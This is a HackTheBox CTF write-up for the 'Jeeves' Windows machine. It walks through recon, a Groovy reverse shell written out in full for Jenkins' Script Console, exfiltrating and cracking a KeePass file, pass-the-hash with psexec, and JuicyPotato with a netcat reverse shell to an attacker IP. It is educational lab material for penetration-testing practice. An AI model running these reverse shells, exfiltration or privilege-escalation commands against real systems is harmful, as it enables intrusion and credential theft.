---
description: >-
  Jeeves HackTheBox Medium Windows machine writeup covering Jenkins Exploitation (Groovy
  Script Console), Breaking KeePass, Pass-the-Hash (Psexec), RottenPotato
  (SeImpersonatePrivilege), with practical enumeration, exploitation, foothold, and privilege
  escalation notes.
icon: windows
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - medium
  - jeeves
  - jenkins-exploitation-groovy-script-console
  - breaking-keepass
  - pass-the-hash-psexec
  - rottenpotato-seimpersonateprivilege
  - alternate-data-streams-ads
  - penetration-testing
  - privilege-escalation
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# Jeeves HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/114" %}

{% hint style="warning" %}
**Skills:**

* Jenkins Exploitation (Groovy Script Console)
* Breaking KeePass
* Pass-the-Hash (Psexec)
* RottenPotato (SeImpersonatePrivilege)
* Alternate Data Streams (ADS)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

We will establish our workspace by creating three folders to store important content, exploits and reconnaissance results using Nmap

<figure><img src="../../../.gitbook/assets/image (898).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (899).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.63 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C40E6757-C774-4E02-9C5D-EEA5CEEF2468}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (80.135.445.50000)

<figure><img src="../../../.gitbook/assets/image (900).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,135,445,50000 10.10.10.63 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (902).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (903).png" alt=""><figcaption></figcaption></figure>

The HTTP port constantly redirects to a `error.html` page. No other usable information was found.

<figure><img src="../../../.gitbook/assets/image (904).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (905).png" alt=""><figcaption></figcaption></figure>

### Port 445 - SMB

We try to list SMB shares with `smbmap` and `smbclient`:

```bash
smbmap -H 10.10.10.63 -u 'null'
smbmap -H 10.10.10.63
```

```bash
smbclient -L 10.10.10.63 -N
```

However, the session fails with the following error:

```
session setup failed: NT_STATUS_ACCESS_DENIED
```

We use `crackmapexec` to collect machine information:

```bash
crackmapexec smb 10.10.10.63
```

Outcome:

* **OS** : Windows 10 Pro 10586 x64
* **Machine name**: JEEVES
* **Domain**: Jeeves

<figure><img src="../../../.gitbook/assets/image (906).png" alt=""><figcaption></figcaption></figure>

### **Port 50000 - Jenkins**

<figure><img src="../../../.gitbook/assets/image (907).png" alt=""><figcaption></figcaption></figure>

We launch a directory scan with `gobuster` to explore the content of the HTTP service:

```bash
gobuster dir -u http://10.10.10.63:50000/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 200
```

We discover the directory **/askjeeves**

<figure><img src="../../../.gitbook/assets/image (908).png" alt=""><figcaption></figcaption></figure>

### CMS - Jenkins

<figure><img src="../../../.gitbook/assets/image (909).png" alt=""><figcaption></figcaption></figure>

**Jenkins - Groovy script execution**

The CMS Jenkins is accessible and the **Script Console** option is enabled, allowing us to run Groovy scripts.

<figure><img src="../../../.gitbook/assets/image (910).png" alt=""><figcaption></figcaption></figure>

Example command to test execution:

```groovy
println "ipconfig".execute().text
```

<figure><img src="../../../.gitbook/assets/image (911).png" alt=""><figcaption></figcaption></figure>

### **Exploitation**

#### **Reverse Shell via Groovy Script Console**

To obtain remote access, we proceed as follows:

1. /*/* Listen to our machine on port 443/*/*:

```bash
rlwrap nc -nvlp 443
```

2. /*/* Run the following script in the Groovy/*/* console to establish a shell reverse:

{% code overflow="wrap" %}
```groovy
String host="10.10.14.9";
int port=443;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (912).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (913).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

## **Method 1: Keepass file crack**

In the **Documents** directory of the user **Kosure**, we find a file with the **.kdbx** extension (Keepass file).

<figure><img src="../../../.gitbook/assets/{B4F89894-B8DC-43D7-8F49-C5C0AD0387CD}.png" alt=""><figcaption></figcaption></figure>

/*/* Transfer from Keepass file to our host machine/*/*/
We create an SMB server from our Linux machine to transfer the file. For this we use `smbserver.py`:

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfer from Windows**/
From Windows machine, we copy the **CEH.kdbx** file to our host machine:

```powershell
copy C:/Users/kohsuke/Documents/CEH.kdbx //10.10.14.9/share/
```

<figure><img src="../../../.gitbook/assets/image (895).png" alt=""><figcaption></figcaption></figure>

### **KDBX file hash extract**

To extract the hash from the **KDBX** file, we use the **keepass2john** tool, which is part of **John the Ripper**:

```bash
keepass2john CEH.kdbx
```

<figure><img src="../../../.gitbook/assets/image (896).png" alt=""><figcaption></figcaption></figure>

### **Crackage du hash**

We use **John the Ripper** to perform a brute force attack on the extract hash, with the **rockyou password list. txt**:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

The password discovered is:

* `moonshine1`

<figure><img src="../../../.gitbook/assets/{73E24078-BE61-4C21-B2AF-291236ECEF55}.png" alt=""><figcaption></figcaption></figure>

### **Visualization of Keepass content**

We use **KeepassXC** to open and view the content of **Keepass**

<figure><img src="../../../.gitbook/assets/{56F3C508-D64D-447F-931A-D205498BA437}.png" alt=""><figcaption></figcaption></figure>

After entering the **moonshine1** password, we access several passwords, including a NTLM v2 hash for the user **Administrator**:

<figure><img src="../../../.gitbook/assets/{56F3C508-D64D-447F-931A-D205498BA437}.png" alt=""><figcaption></figcaption></figure>

```bash
aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
```

#### /*/* Audit of NTLM v2 hash with CrackMapExec/*/*

We check if the hash corresponds to an account **Administrator** with **CrackMapExec**:

```bash
crackmapexec smb 10.10.10.63 -u 'Administrator' -H 'aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00'
```

The hash is valid, and we can now carry out an attack **Pass-the-Hash**.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{482B7D81-5A5E-419F-BF3B-4CBC713C9747}.png" alt=""><figcaption></figcaption></figure></div>

### **Pass-the-Hash - PsExec**

We use **PsExec** to connect to the target machine using the discovered NTLM v2. This gives us administrative privileges

```bash
psexec.py WORKGROUP/Administrator@10.10.10.63 -hashes :e0fb1fb85756c24235ff238cbe81fe00
```

We now have full access as an administrator.

<figure><img src="../../../.gitbook/assets/image (894).png" alt=""><figcaption></figcaption></figure>

## **Method 2: Exploitation of the SeImpersonatePrivilege Privilege**

We found that the user has the `SeImpersonatePrivilege` privilege, making him vulnerable to certain privilege enhancement techniques. The command below confirms the presence of this privilege:

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (897).png" alt=""><figcaption></figcaption></figure>

To exploit this vulnerability, we will use **JuicyPotato**, a well-known tool to abuse this privilege in the Windows context.

**Download Required Tools**

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

{% embed url="https://eternallybored.org/misc/netcat/" %}

**Start a SmbFolder** server on our attack machine to serve the files:

```bash
smbserver.py share $(pwd) -smb2support
```

**Transfer files to the target machine** using `Invoke-WebRequest`:

<pre class="language-powershell"><code class="lang-powershell"><strong>copy //10.10.14.9/share/JP.exe
</strong>copy //10.10.14.9/share/nc64.exe
</code></pre>

<figure><img src="../../../.gitbook/assets/{061A85D2-FCDB-4478-AE90-B9D23EC15D76}.png" alt=""><figcaption></figcaption></figure>

**Execution of JuicyPotato for the Escalation Privilege**

We will now run JuicyPotato to get a privileged session. The following command launches JuicyPotato, which runs `cmd.exe` with high privileges and initiates a connection to our attack machine via Netcat:

```powershell
./JP.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c C:/Windows/Temp/privesc/nc64.exe -e cmd 10.10.14.9 1234"
```

**Login to High Session**

To intercept the connection, we listen to port 1234:

```bash
rlwrap nc -nvlp 1234
```

<figure><img src="../../../.gitbook/assets/image (2617).png" alt=""><figcaption></figcaption></figure>

## Flag root - ADS

> Alternative data streams (ADS) are a feature of **NTFS** file systems under Windows that allows to associate multiple data streams with a single file. These additional streams may contain hidden information that is not visible during the traditional file inspection. We will use this feature to discover the **flag root**.

<figure><img src="../../../.gitbook/assets/image (2618).png" alt=""><figcaption></figcaption></figure>

#### **1. Alternative Data Streams (ADS) Check**

We begin by checking if the **hm.txt** file located on the user's desktop **Administrator** contains alternative data streams. To do this, we use the following command:

```bash
dir /r C:/Users/Administrator/Desktop/hm.txt
```

This command lists all alternative data streams associated with **hm.txt** file. If an alternative data stream is present, it will be displayed.

<figure><img src="../../../.gitbook/assets/image (2619).png" alt=""><figcaption></figcaption></figure>

#### **2. Viewing the content of an alternative data stream**

If we find an alternative data stream associated with the file, we can display its content with the following command:

```powershell
more < C:/Users/Administrator/Desktop/hm.txt:root.txt
```

This allows us to read the content of the **root.txt** stream and recover the **flag root:)**

<figure><img src="../../../.gitbook/assets/{9BEF4608-9E98-4CFF-9CDA-891D64DD7959}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4AD5A500-5735-42FF-828E-91A1EF95374C}.png" alt="" width="524"><figcaption></figcaption></figure>
